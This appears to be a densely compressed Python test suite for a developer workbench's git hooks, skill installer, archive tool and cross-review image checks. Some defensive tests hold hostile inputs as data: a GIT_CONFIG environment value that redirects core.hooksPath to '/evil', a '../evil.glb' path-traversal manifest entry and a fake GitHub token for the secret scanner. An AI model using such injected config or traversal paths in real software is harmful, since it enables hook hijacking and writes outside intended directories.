 assert _run_t([str(REPO/_S5),_N6],dict(k,PATH=str(d))).returncode!=0;h=b/'h3';_fast_no_orca(h);e3=_ec(h);sc=b/'sc';sc.mkdir();st=b/'st';st.mkdir();(st/'vault-backup.timer.state').write_text('enabled-runtime');_stub(sc/_R9,f"#!/usr/bin/env python3\nimport pathlib,sys\nst=pathlib.Path({str(st)!r});a=[x for x in sys.argv[1:]if x!='--user'];cmd=a[0]if a else '';rt='--runtime' in a;us=[x for x in a[1:]if not x.startswith('-')]\nif cmd=='is-enabled':\n sf=st/f'{{us[0]}}.state'\n v=sf.read_text().strip()if sf.exists()else 'disabled'\n print(v);sys.exit(0 if v.startswith('enabled')else 1)\nif cmd=='is-active':sys.exit(0 if(st/f'{{us[0]}}.act').exists()else 1)\nif cmd=='enable':\n for u in us:(st/f'{{u}}.state').write_text('enabled-runtime' if rt else 'enabled');('--now' in a)and(st/f'{{u}}.act').write_text('1')\nif cmd=='disable':\n for u in us:(st/f'{{u}}.state').unlink(missing_ok=True)\nif cmd=='stop':\n for u in us:(st/f'{{u}}.act').unlink(missing_ok=True)\nsys.exit(0)\n");assert _run_t([str(REPO/_S5),_N6,_S70],dict(e3,PATH=f"{sc}:{e3['PATH']}",WB_SIMULATE_CHECK_FAIL='1',FACTORIO_BIN=_H0)).returncode!=0;assert(st/'vault-backup.timer.state').read_text()=='enabled-runtime'

def test_fast_w1_visual_static_png_only_and_raster_check(tmp_path:Path):
 tp=tmp_path;import struct,zlib;cr=_load_script('cr_r45',REPO/'bin'/_S6);g=tp/'p.jpg';g.write_bytes(b'\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x02\x00\x00\x01\x00\x01\x00\x00\xff\xd9');h=tp/'ok.gif';h.write_bytes(b'GIF89a'+struct.pack('<HHBBB',1,1,0,0,0)+b'\x2c'+struct.pack('<HHHHB',0,0,1,1,0)+b'\x02\x02\x44\x01\x00\x3b');b=b'WEBP'+b'VP8L\x0f\x00\x00\x00/\x01@\x00\x00\x07\x10\xf5\x8f\xfe\x07"\xa2\xff\x01\x00';c=tp/'ok.webp';c.write_bytes(b'RIFF'+struct.pack('<I',len(b))+b)
 for i in(g,h,c):
  e=False
  try:cr.prepare_visual_attachments([],[str(i)])
  except ValueError as exc:e='png' in str(exc).lower()
  assert e
 def _pch(t,d):return struct.pack('>I',len(d))+t+d+struct.pack('>I',zlib.crc32(t+d)&0xffffffff)
 a=tp/'bad_raster.png';a.write_bytes(b'\x89PNG\r\n\x1a\n'+_pch(b'IHDR',struct.pack(_G9,4,4,8,2,0,0,0))+_pch(b'IDAT',zlib.compress(b'\x00\x11\x22\x33'))+_pch(b'IEND',b''));f=False
 try:cr.prepare_visual_attachments([],[str(a)])
 except ValueError:f=True
 assert f

def test_fast_w2_r45_nested_and_bare_repo_hook_preservation(tmp_path):
 d=tmp_path;h=d/'h';_fast_no_orca(h);e=_ec(h);c=REAL_GIT;a=h/'code/projects/org/app';b=h/'code/git/srv.git';a.parent.mkdir(parents=True);b.parent.mkdir(parents=True);_g(c,d,e,'init','-q','-b','main',str(a));_stub(a/_S25,_S12);_g(c,d,e,'init','-q',_G5,'-b','main',str(b));_stub(b/'hooks/proc-receive',_S12);_inst_ok(e);assert _run_t([c,'-C',str(a),_S31,_S37,_A3,_S2],e).stdout.strip()==str((a/_S44).resolve());assert _run_t([c,_T2,str(b),_S31,_S37,_A3,_S2],e).stdout.strip()==str((b/_F2).resolve())
def test_fast_r45_mountinfo_fail_closed_and_git_config_scrub(tmp_path):
 tp=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbclean as _wbc,wbconf as _wbcf;orig_open=open
 def _deny_mi(f,*a,**kw):
  if str(f)=='/proc/self/mountinfo':raise PermissionError('blocked')
  return orig_open(f,*a,**kw)
 import builtins as _bi;_bi.open=_deny_mi
 try:c=_wbc._check_bind_mount_alias(str(tp),[str(tp/'wt')])
 finally:_bi.open=orig_open
 assert c is not None;b=_wbcf.scrub_git_context_env({'PATH':'/bin',_K1:'/x','GIT_NAMESPACE':'ns','GIT_CONFIG_PARAMETERS':"'core.hooksPath=/evil'",'GIT_CONFIG_COUNT':'1','GIT_CONFIG_KEY_0':_S2,'GIT_CONFIG_VALUE_0':'/evil'});assert 'GIT_NAMESPACE' not in b and 'GIT_CONFIG_PARAMETERS' not in b and('GIT_CONFIG_COUNT' not in b)and('GIT_CONFIG_KEY_0' not in b)and(b['PATH']=='/bin')
def test_fast_r46_uninstall_skill_symlink_and_missing_repo_skill(tmp_path):
 f=tmp_path;h=f/'h';_fast_no_orca(h);e=_ec(h);_inst_ok(e);d=f/'outside';d.mkdir();g=d/_S53;g.write_text('OUTSIDE_SAFE\n');b=h/_S68;(b/_S53).unlink();b.rmdir();b.mkdir();(b/'sub').symlink_to(d);a=h/'.agents/skills/retired-old-skill';a.mkdir(parents=True);(a/_S53).write_text('# retired\n');(a/'custom.md').write_text('KEEP_RETIRED_CUSTOM\n');i=h/_S47;c=json.loads(i.read_text());c[_Q4].append(str(a));c.setdefault(_T3,{})[str(b)]={'sub/SKILL.md':'a'*64};c[_T3][str(a)]={_S53:__import__('hashlib').sha256(b'# retired\n').hexdigest()};i.write_text(json.dumps(c));assert _rc0([str(REPO/_S5),_S20],e);assert g.read_text()=='OUTSIDE_SAFE\n' and(a/'custom.md').read_text()=='KEEP_RETIRED_CUSTOM\n' and(not(a/_S53).exists())
def test_fast_r46_archive_before_cleanup_dest_mutation(tmp_path):
 tp=tmp_path;am=_load_script('arch_r46',REPO/'bin'/_S14);v=tp/_A1;(v/_N4).mkdir(parents=True);s=tp/'s';s.mkdir();(s/_H4).write_text('NEW\n');d=v/'Plans/d';d.mkdir();(d/_D7).write_text(_B0);st=tp/'st'
 def _corrupt_pub():
  (d/_H4).unlink()
 a={k:os.environ.get(k)for k in('HOME',_S11,_S0)};os.environ.update({'HOME':str(tp),_S11:str(v),_S0:str(st)})
 try:rc=am.main([str(s),str(d),_S75],_before_cleanup_hook=_corrupt_pub)
 finally:
  for k,b in a.items():
   if b is None:os.environ.pop(k,None)
   else:os.environ[k]=b
 assert rc==2 and any((p.read_text()==_B0 for p in tp.rglob(_D7)))
def test_fast_w2_w7_r46_vault_manifest_enforced_and_deep_nested_repo(tmp_path:Path):
 c=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbverify as _wbv;h=c/'h';_fast_no_orca(h);e=_ec(h);a=REAL_GIT;b=h/'code/company/product/team/group/service/sub/repo';b.parent.mkdir(parents=True);_g(a,c,e,'init','-q','-b','main',str(b));_stub(b/_S25,_S12);_inst_ok(e);assert _run_t([a,'-C',str(b),_S31,_S37,_A3,_S2],e).stdout.strip()==str((b/_S44).resolve());v=h/_A1;d=c/'vb.git';_init_bare(d,e);_g(a,c,e,'init','-q','-b','main',str(v));_setup_repo_cfg(v,d,e);(v/'Note.md').write_text('# ok\n');_gac(v,e,'n','Note.md');ho=_run_t([a,'-C',str(v),_S41,'HEAD'],e).stdout.strip();f={_R8:str(v)};assert _wbv.evaluate_workbench_pre_push(str(v),f"refs/heads/main {ho} refs/heads/main {'0'*40}\n".encode(),env=e,cfg=f)[0]==0;(v/_S55).write_text(json.dumps({'files':['gone.png'],_A5:[{'path':'gone.png',_Q5:'b'*64,'bytes':10,'executable':False}]}));_gac(v,e,'bad',_S55);g=_run_t([a,'-C',str(v),_S41,'HEAD'],e).stdout.strip();assert _wbv.evaluate_workbench_pre_push(str(v),f"refs/heads/main {g} refs/heads/main {ho}\n".encode(),env=e,cfg=f)[0]!=0
def test_fast_w1_r2_blocker_consumes_r1_receipt(tmp_path):
 b=tmp_path;a=_load_script('cr_r46w1',REPO/'bin'/_S6);f=b/'plan.md';f.write_text('# Plan\n');c=b/'n.md';c.write_text('codex:F1: Fixed x.\n');e=b/'st';d=os.environ.get(_S0);os.environ[_S0]=str(e)
 try:
  a.write_marker([str(f)],_A0,'plan','Verdict: ISSUES\n### Major\n- fix x\n',round_num=1,verdict=_K4,has_blockers=False,opposite_family_ok=True);assert a._has_prior_round1_evidence('plan','','',[str(f)],str(c))is True;a.write_marker([str(f)],_A0,'plan','Verdict: ISSUES\n### Blocker\n- broken y\n',round_num=2,verdict=_K4,has_blockers=True,opposite_family_ok=True);assert a._has_prior_round1_evidence('plan','','',[str(f)],str(c))is False
 finally:
  if d is None:
   os.environ.pop(_S0,None)
  else:
   os.environ[_S0]=d
def test_fast_w3_slice(tmp_path:Path):
 a=_load_script('wbr_fw3',REPO/'bin'/_S66);h=a.extract_selected_adapter_records('INFO bevy_render::renderer: AdapterInfo { name: "llvmpipe", device_type: Cpu, driver: "llvmpipe", backend: Vulkan }');assert a.verify_adapter_records(_S59,h)[0]is True and a.verify_adapter_records(_S51,h)[0]is False
def test_fast_w5_slice(tmp_path:Path):
 f=tmp_path;g=f/'mem';g.mkdir(mode=0o700);(g/'m1.md').write_text('---\nname: Subagent slicing\ntype: feedback\nscope: global\ntags: subagent, worker\n---\nSplit subagent tracks touching >5 files.\n');i=_load_script('mi_fw5',REPO/_F2/_S71)
 with _inproc_env(_ec(f),{_B9:str(g),_S0:str(f/'mst'),'WB_REVIEW_SANDBOX':'1'}):
  assert i.handle({'event':_A9,_A9:'spawn subagent',_S13:'s1'})is None;os.environ.pop('WB_REVIEW_SANDBOX',None);assert i.handle({'event':_A9,_A9:'spawn subagent',_S13:'s1'})is not None
def test_fast_w6_slice(tmp_path:Path):
 f=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbvault as _wbv;b=f/_A1;(b/'Projects').mkdir(parents=True);(b/'Projects/T.md').write_text('# T\n## Next session (start here)\n- **2026-12-27 | Keep**\n  ```md\n  - **2026-12-01 | InsideFence**\n  ```\n- **2026-12-10 | ArchiveMe**\n');n,_=_wbv.compact_project(str(b),'T');assert n==0 and 'InsideFence' in(b/'Projects/T.md').read_text()and 'ArchiveMe' in(b/'Projects/T - History.md').read_text()
def test_fast_w7_slice(tmp_path:Path):
 f=tmp_path;import sys as _sys,time as _tm
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbhook as _wbh;c=_load_script('wbs_fw7',REPO/'bin'/_S27);j=f/'timings.log';now_s=_tm.strftime('%Y-%m-%dT%H:%M:%S');j.write_text(''.join(f'{now_s}\twait-guard.sh\tpre_tool\tquiet\t0\t1.2\t0.4\n' for _ in range(9000)));assert _wbh.timing_summary(hours=24,path=str(j),deadline_mono=_tm.perf_counter()-0.01)is None;o=c._Deadline(_tm.perf_counter()-1.0,10.0,deep=False);p=c.section_runtime({_R8:str(f/_A1)},dl=o);assert any('deferred' in ln for ln in p)
def test_fast_r47_install_modified_skill_preserved_on_install_and_uninstall(tmp_path):
 f=tmp_path;c=f/'h1';_fast_no_orca(c);g=_ec(c);a=c/_S68;a.mkdir(parents=True);(a/_S53).write_text('# Pre-existing custom skill\n');assert _run_t([str(REPO/_S5)],g).returncode!=0 and(a/_S53).read_text()=='# Pre-existing custom skill\n';d=f/'h2';_fast_no_orca(d);e=_ec(d);_inst_ok(e);b=d/_S68;(b/_S53).write_text(_F3);assert _run_t([str(REPO/_S5)],e).returncode!=0 and(b/_S53).read_text()==_F3;h=_run_t([str(REPO/_S5),_S20],e);assert h.returncode==0 and(b/_S53).read_text()==_F3
def test_fast_r47_archive_noreplace_and_empty_dest_post_verify(tmp_path):
 tp=tmp_path;am=_load_script('arch_r47',REPO/'bin'/_S14)
 for a in('new_dest','empty_dest'):
  sub=tp/a;v=sub/_A1;(v/_N4).mkdir(parents=True);s=sub/'s';s.mkdir();(s/_H4).write_text('NEW\n');d=v/'Plans/d'
  if a=='empty_dest':d.mkdir()
  rg=sub/'rg';rg.mkdir();(rg/_M5).write_text(_T9);st=sub/'st'
  def _swap_pre_pub(sr=st/_A8,pk=sub/'pk',r=rg):
   a=[p for p in sr.iterdir()if _E1 in p.name];assert len(a)==1;os.rename(a[0],pk);os.rename(r,a[0])
  b={k:os.environ.get(k)for k in('HOME',_S11,_S0)};os.environ.update({'HOME':str(sub),_S11:str(v),_S0:str(st)})
  try:rc=am.main([str(s),str(d)],_at_exchange_syscall_hook=_swap_pre_pub)
  finally:
   for k,c in b.items():
    if c is None:os.environ.pop(k,None)
    else:os.environ[k]=c
  assert rc==2 and(not list(v.rglob(_M5)))
def test_fast_w3_w2_protected_branch_delete_and_adapter_dup_fields(tmp_path:Path):
 c=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbverify as _wbv;a=_load_script('wbr_r47',REPO/'bin'/_S66);b=REAL_GIT;e=_ec(c);r=c/'r';_g(b,c,e,'init','-q','-b','main',str(r));_g(b,r,e,_S31,_S50,'t@e.com');_g(b,r,e,_S31,_S52,'T');(r/'a').write_text('1');_gac(r,e,'c','a');ho=_run_t([b,'-C',str(r),_S41,'HEAD'],e).stdout.strip();assert _wbv.evaluate_workbench_pre_push(str(r),f"(delete) {'0'*40} refs/heads/main {ho}\n".encode(),env=dict(e,REVIEW_SKIP='try'))[0]!=0;assert _wbv.evaluate_workbench_pre_push(str(r),f"(delete) {'0'*40} refs/heads/feat/old {ho}\n".encode(),env=e)[0]==0;assert a.verify_adapter_records(_S51,a.extract_selected_adapter_records('SELECTED_ADAPTER: name="RTX" device_type=DiscreteGpu device_type=Cpu backend=Vulkan'))[0]is False;assert a.verify_adapter_records(_S51,a.extract_selected_adapter_records('INFO bevy_render::renderer: AdapterInfo { name: "RTX", device_type: DiscreteGpu, device_type: Cpu, backend: Vulkan }'))[0]is False
def test_fast_r47_apng_multiframe_gif_and_clean_blob_cache(tmp_path):
 tp=tmp_path;import struct,zlib;cr=_load_script('cr_r47',REPO/'bin'/_S6)
 def _ch(t,d):
  return struct.pack('>I',len(d))+t+d+struct.pack('>I',zlib.crc32(t+d)&4294967295)
 _c=tp/'a.png';_c.write_bytes(b'\x89PNG\r\n\x1a\n'+_ch(b'IHDR',struct.pack(_G9,1,1,8,2,0,0,0))+_ch(b'acTL',struct.pack('>II',2,0))+_ch(b'IDAT',zlib.compress(b'\x00\x11"3'))+_ch(b'IEND',b''));_a=False
 try:cr.prepare_visual_attachments([],[str(_c)])
 except ValueError:_a=True
 assert _a;h=b','+struct.pack('<HHHHB',0,0,1,1,0)+b'\x02\x02D\x01\x00';_d=tp/'a.gif';_d.write_bytes(b'GIF89a'+struct.pack('<HHBBB',1,1,0,0,0)+h+h+b';');_b=False
 try:cr.prepare_visual_attachments([],[str(_d)])
 except ValueError:_b=True
 assert _b;rg=REAL_GIT;e=_ec(tp);r=tp/'bcr';_g(rg,tp,e,'init','-q','-b','main',str(r));_g(rg,r,e,_S31,_S50,_B3);_g(rg,r,e,_S31,_S52,'T');(r/'a').write_text('1');_gac(r,e,'c0','a');b0=_run_t([rg,'-C',str(r),_S41,'HEAD'],e).stdout.strip();(r/'clean.bin').write_bytes(b'\x00\x01CLEAN_BIN\x00');_gac(r,e,'c1','clean.bin');b1=_run_t([rg,'-C',str(r),_S41,'HEAD'],e).stdout.strip();c=_run_t([rg,'-C',str(r),_S41,'HEAD:clean.bin'],e).stdout.strip();j='ghp_'+('Q'*34);(r/'sec.bin').write_bytes(b'\x00\x02'+j.encode()+b'\x00');_gac(r,e,'c2','sec.bin');b2=_run_t([rg,'-C',str(r),_S41,'HEAD'],e).stdout.strip();f=_run_t([rg,'-C',str(r),_S41,'HEAD:sec.bin'],e).stdout.strip();b=os.environ.get(_S0);os.environ[_S0]=str(tp/'cbs')
 try:
  assert cr.scan_commit_range_secrets(str(r),b0,b1)is None;cp,cv,i=cr._clean_blob_cache_state();assert c in i;assert cr.scan_commit_range_secrets(str(r),b0,b1)is None;assert cr.scan_commit_range_secrets(str(r),b1,b2)is not None;_,_,g=cr._clean_blob_cache_state();assert f not in g;a=cr.SECRET_PATTERNS;cr.SECRET_PATTERNS=list(a)+[('test_extra','NEVER_MATCH_999')]
  try:assert cr._clean_blob_cache_state()[2]==set()
  finally:cr.SECRET_PATTERNS=a
 finally:
  if b is None:os.environ.pop(_S0,None)
  else:os.environ[_S0]=b
def test_fast_r48_empty_dest_ok_and_noreplace_fail_closed(tmp_path):
 tp=tmp_path;am=_load_script('arch_r48',REPO/'bin'/_S14);v=tp/_A1;(v/_N4).mkdir(parents=True);s=tp/'s';s.mkdir();(s/_H4).write_text('NEW\n');b=v/'Plans/emp';b.mkdir();st=tp/'st';d={k:os.environ.get(k)for k in('HOME',_S11,_S0)};os.environ.update({'HOME':str(tp),_S11:str(v),_S0:str(st)})
 try:
  assert am.main([str(s),str(b)])==0 and(b/_H4).read_text()=='NEW\n'
  for err_no in(22,38):
   d_nf=v/_N4/f'nf{err_no}';c=am._linux_rename_exchange
   def _sim_unsup(*a,_e=err_no,_dd=d_nf,**kw):_dd.mkdir(exist_ok=True);(_dd/'concurrent.txt').write_text('RACE\n');return(False,_e)
   am._linux_rename_exchange=_sim_unsup
   try:e=am.main([str(s),str(d_nf)])
   finally:am._linux_rename_exchange=c
   assert e!=0 and(d_nf/'concurrent.txt').read_text()=='RACE\n'
 finally:
  for k,f in d.items():
   if f is None:os.environ.pop(k,None)
   else:os.environ[k]=f
def test_fast_r48_legacy_frontmatter_edit_and_lab_skill_ownership(tmp_path):
 tp=tmp_path;h=tp/'h';_fast_no_orca(h);e=_ec(h);sk=h/_S68;sk.mkdir(parents=True);b='---\nname: cross-review\n---\n# User customized legacy skill\n';(sk/_S53).write_text(b);c=h/_S47;c.parent.mkdir(parents=True);c.write_text(json.dumps({_Q4:[str(sk)]}));assert _run_t([str(REPO/_S5)],e).returncode!=0 and(sk/_S53).read_text()==b;h2=tp/'h2';_fast_no_orca(h2);e2=_ec(h2);d=h2/'code/factorio-agent-lab/skills/headless-testing';d.mkdir(parents=True);(d/_S53).write_text('---\nname: headless-testing\n---\n');a=h2/'.agents/skills/headless-testing';a.mkdir(parents=True);(a/_S53).write_text('# User custom headless-testing\n');assert _run_t([str(REPO/_S5)],e2).returncode!=0 and not a.is_symlink()and(a/_S53).read_text()=='# User custom headless-testing\n'
def test_fast_r48_source_mount_visual_isolation_webp_and_help(tmp_path):
 tp=tmp_path;import struct,sys as _sys,zlib
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbclean as _wbc,wbverify as _wbv;cr=_load_script('cr_r48',REPO/'bin'/_S6);wt=tp/'wt';(wt/'dist/mnt').mkdir(parents=True);(wt/'dist/mnt/f.bin').write_bytes(b'EXT');(wt/'.git').write_text(f"gitdir: {tp/'gd'}\n");mi=f'99 1 259:9 /ext {wt/"dist/mnt"} rw - ext4 /dev/sdb1 rw\n88 1 259:2 / {tp} rw - ext4 /dev/sda1 rw\n';m=_wbc.inspect_unique_dist_artifacts(wt,_mountinfo_text=mi);assert not m['ok']and m['unsafe']
 def _ch(t,d):return struct.pack('>I',len(d))+t+d+struct.pack('>I',zlib.crc32(t+d)&0xffffffff)
 p1=tp/'p1.png';p2=tp/'p2.png';ih=_ch(b'IHDR',struct.pack(_G9,1,1,8,2,0,0,0));ie=_ch(b'IEND',b'');p1.write_bytes(b'\x89PNG\r\n\x1a\n'+ih+_ch(b'IDAT',zlib.compress(b'\x00\x01\x02\x03'))+ie);p2.write_bytes(b'\x89PNG\r\n\x1a\n'+ih+_ch(b'IDAT',zlib.compress(b'\x00\x09\x08\x07'))+ie);nf=tp/'n.md';nf.write_text('codex:F1: Fixed edge contrast.\n');i=os.environ.get(_S0);os.environ[_S0]=str(tp/'vst')
 try:
  v1=[('CANDIDATE',str(p1),'s1')];v2=[('CANDIDATE',str(p2),'s2')];cr.write_marker([],_A0,_C1,'Verdict: ISSUES\n### Major\n- x\n',round_num=1,verdict=_K4,has_blockers=False,opposite_family_ok=True,visual_items=v1);assert cr._has_prior_round1_evidence(_C1,'','',[],str(nf),visual_items=v1)is True;assert cr._has_prior_round1_evidence(_C1,'','',[],str(nf),visual_items=v2)is False
 finally:
  if i is None:os.environ.pop(_S0,None)
  else:os.environ[_S0]=i
 g=_ec(tp);_stub(tp/_S57,'#!/bin/sh\ncat >/dev/null\nprintf "Verdict: ISSUES\\n### Major\\n- edge contrast\\n"\n');c=tp/'.local/share/factorio-workbench/state/cross-review/latest.json';e=tp/'ref1.png';f=b'\x89PNG\r\n\x1a\n'+ih+_ch(b'IDAT',zlib.compress(b'\x00\x02\x02\x02'))+ie;e.write_bytes(f)
 with _inproc_env(g):
  assert cr.main([_S9,_A0,_S32,_C1,_S33,'v','--ref',str(e),_D2,str(p1)])==0;assert cr.main([_S9,_A0,_S32,_C1,_S33,'v','--ref',str(e),_D2,str(p2),_S73,'2',_S84,str(nf)])==0 and json.loads(c.read_text())['verdict']==_K4;e.write_bytes(b'\x89PNG\r\n\x1a\n'+ih+_ch(b'IDAT',zlib.compress(b'\x00\x07\x07\x07'))+ie);assert cr.main([_S9,_A0,_S32,_C1,_S33,'v','--ref',str(e),_D2,str(p1),_S73,'2',_S84,str(nf)])==0 and json.loads(c.read_text())['verdict']==_K4;e.write_bytes(f);p1.write_bytes(b'\x89PNG\r\n\x1a\n'+ih+_ch(b'IDAT',zlib.compress(b'\x00\x05\x06\x07'))+ie);assert cr.main([_S9,_A0,_S32,_C1,_S33,'v','--ref',str(e),_D2,str(p1),_S73,'2',_S84,str(nf)])==0 and json.loads(c.read_text())['verdict']=='adjudicated_ok'
 h=b'VP8X'+struct.pack('<I',10)+b'\x02\x00\x00\x00\x01\x00\x00\x01\x00\x00';l=b'VP8L\x0f\x00\x00\x00/\x01@\x00\x00\x07\x10\xf5\x8f\xfe\x07"\xa2\xff\x01\x00';o=tp/'anim.webp';n=b'WEBP'+h+l;o.write_bytes(b'RIFF'+struct.pack('<I',len(n))+n);j=False
 try:cr.prepare_visual_attachments([],[str(o)])
 except ValueError:j=True
 assert j;assert _run_t([_E8,str(REPO/'bin/wb-run'),'--help'],_ec(tp)).returncode==0;assert _run_t([_E8,str(REPO/'bin/wb-git-pre-push'),'--help'],_ec(tp)).returncode==0;b=tp/'hcli';k=_ec(b);a=tp/'ghext';a.mkdir();_stub(a/_S3,'#!/bin/sh\necho ORIG_EXT\n');(b/_S42).mkdir(parents=True);_wbv.install_pre_push_hook_at(a,str(REPO/'bin/wb-git-pre-push'));(b/_S47).write_text(json.dumps({'git_hooks':{'mode':'wrapped-existing','hooks_dir':str(a),'chained_backup':_S8}}))
 with _inproc_env(k):assert _wbv.uninstall_global_pre_push_cli(b/_S64,dry=False)is True
 assert 'ORIG_EXT' in(a/_S3).read_text()
def test_fast_w1_slice(tmp_path):
 tp=tmp_path;import sys as _sys
 for sp in(str(REPO),str(REPO/'lib')):
  if sp not in _sys.path:_sys.path.insert(0,sp)
 import wbconf as _wbcf;cr=_load_script('cr_w1s',REPO/'bin'/_S6)
 with _inproc_env(_ec(tp)):
  _wbcf.update_quota_cooldowns({_D1:{'expires_at':9999999999.0,_Q6:'q'}});assert _D1 in _wbcf.load_active_quota_cooldowns()and 'agy:gemini' not in _wbcf.load_active_quota_cooldowns();assert cr.reviewer_pool_key('opus',_E4,'claude-opus-5-5-high')[2]==_D1;assert cr.reviewer_pool_key(_E4,_E4,'gemini-3-pro')[2]=='agy:gemini'
def test_fast_w2_slice(tmp_path):
 import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbverify as _wbv;b,c,a=_wbv.parse_archive_manifest_strict(json.dumps({_A5:[{'path':'../evil.glb',_Q5:'a'*64}]}));assert b is None and a
def test_fast_w4_slice(tmp_path):
 tp=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbclean as _wbc;wt=tp/'w4wt';pr=tp/'w4pr';(wt/'dist').mkdir(parents=True);pr.mkdir();(wt/'.git').write_text(f"gitdir: {tp/'gdw4'}\n");(wt/'dist/pkg.zip').write_bytes(b'PK123');a=_wbc.inspect_unique_dist_artifacts(wt,primary_repo=pr);assert not a['ok']and len(a['unique'])==1
def test_r49_round1_codex_findings(tmp_path):
 tp=tmp_path;import struct,sys as _sys,zlib
 for sp in(str(REPO),str(REPO/'lib')):
  if sp not in _sys.path:_sys.path.insert(0,sp)
 import install as _inst,wbconf as _wbcf,wbverify as _wbv;cr=_load_script('cr_r49',REPO/'bin'/_S6);l=_load_script('rg_r49',REPO/_F2/_D0);e=_load_script('wbs_r49',REPO/'bin'/_S27);i=os.environ.get(_S93);os.environ[_S93]='/tmp/host-xdg-leak'
 try:
  with _inproc_env(_ec(tp)):assert _S93 not in os.environ
  assert os.environ.get(_S93)=='/tmp/host-xdg-leak'
 finally:
  if i is None:os.environ.pop(_S93,None)
  else:os.environ[_S93]=i
 w=tp/'src_sk';w.mkdir();(w/_S53).write_text('NEW_SK\n');m=tp/'pdir';m.mkdir();n=m/'sk';n.mkdir();(n/_S53).write_text('OLD_SK\n');o=m/f'.sk.{os.getpid()}.dirtmp';o.mkdir();(o/_M4).write_text('KEEP_DT\n');f=m/f'.sk.{os.getpid()}.old';f.mkdir();(f/_M4).write_text('KEEP_OLD\n');_inst._place(w,n,symlink=False,executable=False,dry=False);assert(n/_S53).read_text()=='NEW_SK\n' and(o/_M4).read_text()=='KEEP_DT\n' and(f/_M4).read_text()=='KEEP_OLD\n'
 def _ch(t,d):return struct.pack('>I',len(d))+t+d+struct.pack('>I',zlib.crc32(t+d)&0xffffffff)
 ih=_ch(b'IHDR',struct.pack(_G9,1,1,8,2,0,0,0));ie=_ch(b'IEND',b'');I=_ch(b'IDAT',zlib.compress(b'\x00\x01\x02\x03'));q=[]
 for ix in range(18):
  ip=tp/f'm_{ix}.png';ip.write_bytes(b'\x89PNG\r\n\x1a\n'+ih+I+ie);q.append(str(ip))
 j=False
 try:cr.prepare_visual_attachments([],q)
 except ValueError:j=True
 assert j;k=getattr(cr,'MAX_TOTAL_VISUAL_BYTES',None);cr.MAX_TOTAL_VISUAL_BYTES=120
 try:
  s=False
  try:cr.prepare_visual_attachments([q[0]],[q[1],q[2]])
  except ValueError:s=True
  assert s
 finally:
  if k is not None:cr.MAX_TOTAL_VISUAL_BYTES=k
 rg=REAL_GIT;c=tp/'hrm';_fast_no_orca(c);a=dict(_ec(c),FACTORIO_BIN=_H0,WB_SKIP_VAULT_SEED='1');y=c/'code/app';p=c/'projects/game';_g(rg,tp,a,'init','-q','-b','main',str(y));_g(rg,tp,a,'init','-q','-b','main',str(p));_stub(p/_S25,_S12)
 with _inproc_env(a):
  assert _inst.main([_C8,_G3,'repo',_S30,str(p)])==0;assert _inst.main([_A4])==0
 assert _run_t([rg,_S31,_S92,str(c/_S45),_A3,_S2],a).returncode!=0;assert _wbv._is_active_managed_pre_push(_wbv.resolve_effective_hooks_dir(y)/_S3);assert _wbv._is_active_managed_pre_push(_wbv.resolve_effective_hooks_dir(p)/_S3)and(p/_S25).is_file();A=tp/'up.git';B=tp/'or.git';C=tp/'f2.git';_init_bare(A,a);_init_bare(B,a);_init_bare(C,a);fk=tp/'fk';_g(rg,tp,a,'init','-q','-b','main',str(fk));_setup_repo_cfg(fk,B,a);_g(rg,fk,a,_B1,'add',_E2,str(A));(fk/'a.rs').write_text('fn a(){}\n');_gac(fk,a,'c0','a.rs');_g(rg,fk,dict(a,REVIEW_SKIP='s'),'push','-q',_E2,'main');_g(rg,fk,dict(a,REVIEW_SKIP='s'),'push','-q',_S34,'main');_g(rg,fk,a,_S31,_S97,'base');_g(rg,fk,a,_S21,'-q','-b','feat-fk',_B6);(fk/'a.rs').write_text('fn unrev_remote(){}\n');_gac(fk,a,'unrev','a.rs');_g(rg,fk,a,'push','-q',_S34,'feat-fk');_g(rg,fk,a,_B8,_A6,_B6);(fk/'a.rs').write_text('fn local_rev(){}\n');_gac(fk,a,'rev','a.rs');_stub_cdx_ok(c);z=_wbcf.git_common_dir(str(fk));r=_run_t([rg,'-C',str(fk),_S41,_B6],a).stdout.strip();E=_run_t([rg,'-C',str(fk),_S41,'HEAD'],a).stdout.strip();F=_run_t([rg,'-C',str(fk),_S41,_J2],a).stdout.strip()
 with _inproc_env(a):
  _wbcf.write_code_review_marker(z,F,target_commit_oid=E,base_oid=r,kind='code',verdict='ok',authorizes_push=True,has_blockers=False,reviewer=_A0,round_num=1);h=l.handle({'tool':_P3,_S13:'s49','cwd':str(fk),_S36:_S24})
 assert isinstance(h,dict)and h.get('decision')=='deny'and 'origin/feat-fk' in h.get(_Q6,'');_g(rg,fk,a,_S21,'-q','-b','feat-amb',_B6);(fk/'a.rs').write_text('fn amb(){}\n');_gac(fk,a,'amb','a.rs');_g(rg,fk,a,_B1,'add','fork2',str(C));G=_run_t([rg,'-C',str(fk),_S41,'HEAD'],a).stdout.strip();H=_run_t([rg,'-C',str(fk),_S41,_J2],a).stdout.strip()
 with _inproc_env(a):
  _wbcf.write_code_review_marker(z,H,target_commit_oid=G,base_oid=r,kind='code',verdict='ok',authorizes_push=True,has_blockers=False,reviewer=_A0,round_num=1);u=l.handle({'tool':_P3,_S13:'s49','cwd':str(fk),_S36:_S24})
 assert isinstance(u,dict)and u.get('decision')=='deny';_g(rg,fk,a,_S31,'branch.feat-amb.pushRemote',_S34)
 with _inproc_env(a):
  assert l.handle({'tool':_P3,_S13:'s49','cwd':str(fk),_S36:_S24})is None
